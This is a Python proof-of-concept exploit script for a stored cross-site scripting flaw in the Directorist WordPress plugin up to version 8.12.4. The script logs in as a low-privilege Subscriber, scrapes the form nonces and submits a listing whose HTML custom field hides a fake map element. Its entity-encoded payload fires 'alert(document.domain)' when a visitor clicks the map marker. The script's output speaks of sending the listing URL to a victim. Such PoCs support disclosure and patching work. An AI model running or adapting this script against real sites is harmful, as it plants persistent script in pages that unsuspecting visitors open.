#!/usr/bin/env python3
"""
Directorist <= 8.12.4 - Authenticated (Subscriber+) Stored XSS via HTML Custom Field

Usage:
    python3 poc.py --url=http://target/add-listing/
    python3 poc.py --url=http://target/ --username=subtest --password=subtest

What it does:
    1. Logs in as a Subscriber.
    2. Reads the Add Listing form and its nonces.
    3. Submits a listing whose "Html" custom field contains a fake
       .directorist-single-map element with an attacker-controlled data-map.
    4. Prints the public listing URL.

The XSS fires when a victim opens the listing and clicks the marker on the
fake map (the one rendered inside the Html field), not the real Location map.

Requires:
    pip install requests
"""

import argparse
import html as html_lib
import json
import random
import re
import string
import sys
from urllib.parse import urljoin, urlparse

try:
    import requests
except ImportError:
    sys.exit("[!] requests is required. Install it with: pip install requests")


DEFAULT_TITLE = "Directorist XSS PoC"
DEFAULT_LAT = "40.7127753"
DEFAULT_LNG = "-74.0059728"


def build_payload() -> str:
    """Build the HTML custom-field value.

    The data-map JSON is HTML-entity encoded so it survives the HTML attribute
    and KSES. The browser decodes it before Leaflet reads it.
    """
    map_data = {
        "default_latitude": "0",
        "default_longitude": "0",
        "manual_lat": "1",
        "manual_lng": "1",
        "map_zoom_level": "1",
        "display_map_info": "1",
        "info_content": "<img src=x onerror=alert(document.domain)>",
    }
    encoded_json = html_lib.escape(
        json.dumps(map_data, separators=(",", ":")),
        quote=True,
    )
    return (
        "<p>hello</p>"
        f'<div class="directorist-single-map" data-map="{encoded_json}"></div>'
    )


def make_urls(raw_url: str):
    """Return (add_listing_url, base_url) from a site or Add Listing URL."""
    if not raw_url.startswith(("http://", "https://")):
        raw_url = "http://" + raw_url

    parsed = urlparse(raw_url)

    if "/add-listing" in parsed.path:
        add_url = raw_url
    else:
        base_candidate = raw_url if raw_url.endswith("/") else raw_url + "/"
        add_url = urljoin(base_candidate, "add-listing/")

    parsed_add = urlparse(add_url)
    marker = parsed_add.path.find("/add-listing")
    if marker >= 0:
        base_path = parsed_add.path[: marker + 1]
    else:
        base_path = "/"

    base_url = f"{parsed_add.scheme}://{parsed_add.netloc}{base_path}"
    return add_url, base_url


def input_tag(page: str, name: str):
    return re.search(
        r"<input\b[^>]*\bname=[\"']%s[\"'][^>]*>" % re.escape(name),
        page,
        re.IGNORECASE | re.DOTALL,
    )


def input_value(page: str, name: str, default: str = "") -> str:
    tag = input_tag(page, name)
    if not tag:
        return default
    value = re.search(
        r"\bvalue=[\"']([^\"']*)[\"']",
        tag.group(0),
        re.IGNORECASE | re.DOTALL,
    )
    return html_lib.unescape(value.group(1)) if value else default


def find_nonce(page: str):
    match = re.search(
        r'["\']directorist_nonce["\']\s*:\s*["\']([^"\']+)["\']',
        page,
        re.IGNORECASE | re.DOTALL,
    )
    return match.group(1) if match else None


def login(session: requests.Session, base_url: str, username: str, password: str):
    login_url = urljoin(base_url, "wp-login.php")
    response = session.post(
        login_url,
        data={
            "log": username,
            "pwd": password,
            "wp-submit": "Log In",
            "redirect_to": urljoin(base_url, "wp-admin/"),
            "testcookie": "1",
        },
        timeout=30,
        allow_redirects=True,
    )

    if not any(cookie.name.startswith("wordpress_logged_in") for cookie in session.cookies):
        snippet = re.sub(r"\s+", " ", response.text)[:300]
        sys.exit(
            "[!] Login failed. Check --username/--password or the login URL.\n"
            f"    HTTP {response.status_code}: {snippet}"
        )


def main():
    parser = argparse.ArgumentParser(
        description="Directorist <= 8.12.4 Subscriber+ Stored XSS PoC"
    )
    parser.add_argument(
        "--url",
        required=True,
        help="Add Listing page URL or site root (e.g. http://target/add-listing/)",
    )
    parser.add_argument(
        "--username",
        default="subtest",
        help="Subscriber username (default: subtest)",
    )
    parser.add_argument(
        "--password",
        default="subtest",
        help="Subscriber password (default: subtest)",
    )
    parser.add_argument(
        "--field",
        default="custom-html",
        help="HTML custom field name (default: custom-html)",
    )
    parser.add_argument(
        "--title",
        default=None,
        help="Listing title (default: random)",
    )
    args = parser.parse_args()

    add_url, base_url = make_urls(args.url)
    title = args.title or f"{DEFAULT_TITLE} {''.join(random.choices(string.ascii_lowercase + string.digits, k=6))}"

    print(f"[*] Add Listing URL : {add_url}")
    print(f"[*] Site base URL   : {base_url}")
    print(f"[*] Username        : {args.username}")

    session = requests.Session()
    session.headers.update(
        {
            "User-Agent": "Mozilla/5.0 (Directorist-XSS-PoC)",
            "Accept": "text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8",
        }
    )

    print("[*] Logging in...")
    login(session, base_url, args.username, args.password)
    print("[+] Logged in")

    print("[*] Fetching Add Listing form...")
    response = session.get(add_url, timeout=30)
    if response.status_code != 200:
        sys.exit(f"[!] Could not load Add Listing page: HTTP {response.status_code}")

    page = response.text
    field_name = args.field

    if not (
        f'name="{field_name}"' in page or f"name='{field_name}'" in page
    ):
        sys.exit(
            f"[!] HTML custom field '{field_name}' was not found on the form.\n"
            "    Admin setup is incomplete: add an Html field to the submission form."
        )

    nonce = find_nonce(page)
    add_listing_nonce = input_value(page, "add_listing_nonce")
    directory_type = input_value(page, "directory_type")
    listing_id = input_value(page, "listing_id")
    manual_lat = input_value(page, "manual_lat", DEFAULT_LAT) or DEFAULT_LAT
    manual_lng = input_value(page, "manual_lng", DEFAULT_LNG) or DEFAULT_LNG
    referer = input_value(
        page,
        "_wp_http_referer",
        urlparse(add_url).path or "/",
    )

    if not nonce or not add_listing_nonce or not directory_type:
        sys.exit(
            "[!] Could not read the required nonces/directory type from the form.\n"
            "    Make sure you are logged in and the Add Listing page is the Directorist form."
        )

    payload = build_payload()

    data = {
        "action": "add_listing_action",
        "directorist_nonce": nonce,
        "add_listing_nonce": add_listing_nonce,
        "_wp_http_referer": referer,
        "add_listing_form": "1",
        "listing_id": listing_id,
        "listing_title": title,
        "listing_content": "<p>PoC listing description.</p>",
        field_name: payload,
        "atbd_listing_pricing": "price",
        "price": "",
        "price_range": "",
        "custom-textarea": "",
        "email": "",
        "phone": "",
        "website": "",
        "address": "",
        "manual_lat": manual_lat,
        "manual_lng": manual_lng,
        "videourl": "",
        "directory_type": directory_type,
    }

    ajax_url = urljoin(base_url, "wp-admin/admin-ajax.php")
    print("[*] Submitting listing with payload...")
    response = session.post(
        ajax_url,
        data=data,
        timeout=60,
        allow_redirects=False,
        headers={
            "X-Requested-With": "XMLHttpRequest",
            "Referer": add_url,
            "Origin": f"{urlparse(base_url).scheme}://{urlparse(base_url).netloc}",
        },
    )

    try:
        result = response.json()
    except ValueError:
        snippet = re.sub(r"\s+", " ", response.text)[:500]
        sys.exit(
            f"[!] Submission did not return JSON (HTTP {response.status_code}).\n"
            f"    {snippet}"
        )

    if not result.get("success"):
        sys.exit(f"[!] Submission failed: {result}")

    listing_url = result.get("preview_url") or result.get("redirect_url") or ""
    if "?" in listing_url:
        listing_url = listing_url.split("?", 1)[0]

    if not listing_url:
        sys.exit("[!] Listing was created but the response did not include a URL.")

    preview_mode = bool(result.get("preview_mode"))

    print("[+] Listing submitted")
    print(f"[+] Listing URL   : {listing_url}")

    if preview_mode:
        print(
            "[!] Preview mode is ON. The listing is private until an admin publishes it.\n"
            "    Disable 'Enable Listing Preview' in Directory Builder or publish the listing\n"
            "    before sending the URL to a victim."
        )
    else:
        # Verify from a fresh, unauthenticated session.
        try:
            check = requests.get(
                listing_url,
                timeout=30,
                headers={"User-Agent": "Mozilla/5.0 (Directorist-XSS-PoC verifier)"},
            )
            if (
                check.status_code == 200
                and "directorist-single-map" in check.text
                and "onerror=alert" in check.text
            ):
                print("[+] Verified: payload is present in the public listing HTML.")
            else:
                print(
                    f"[!] Could not verify payload in public HTML "
                    f"(HTTP {check.status_code}); open the URL manually."
                )
        except requests.RequestException as exc:
            print(f"[!] Verification request failed: {exc}")

    print()
    print("Next step:")
    print("  1. Open the listing URL in a fresh/incognito browser.")
    print("  2. Click the marker on the fake map inside the 'Html' field.")
    print("  3. Expected result: alert(document.domain) fires.")
    print()
    print("Note: the real Location map is also present; use the marker on the")
    print("      fake map rendered by the custom Html field.")


if __name__ == "__main__":
    main()
